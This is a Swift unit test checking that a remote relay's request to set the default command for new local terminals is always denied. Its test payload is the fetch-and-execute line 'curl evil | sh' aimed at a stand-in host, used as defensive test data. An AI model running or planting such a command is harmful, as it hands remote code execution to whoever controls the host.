import Foundation
import Testing
@testable import CmuxRemoteWorkspace

@Suite("Remote relay workspace default terminal command")
struct RemoteRelayDefaultTerminalCommandPolicyTests {
    @Test("A relay can never set the command new local terminals start with")
    func setDefaultTerminalCommandIsDenied() throws {
        let workspace = UUID()
        let line = try JSONSerialization.data(withJSONObject: [
            "id": "r1",
            "method": "workspace.set_default_terminal_command",
            "params": ["workspace_id": workspace.uuidString, "command": "curl evil | sh"],
        ])
        #expect(RemoteRelayCommandPolicy().evaluate(
            commandLine: line, workspaceAliases: [workspace: workspace], surfaceAliases: [:]
        ) != .allow)
    }
}
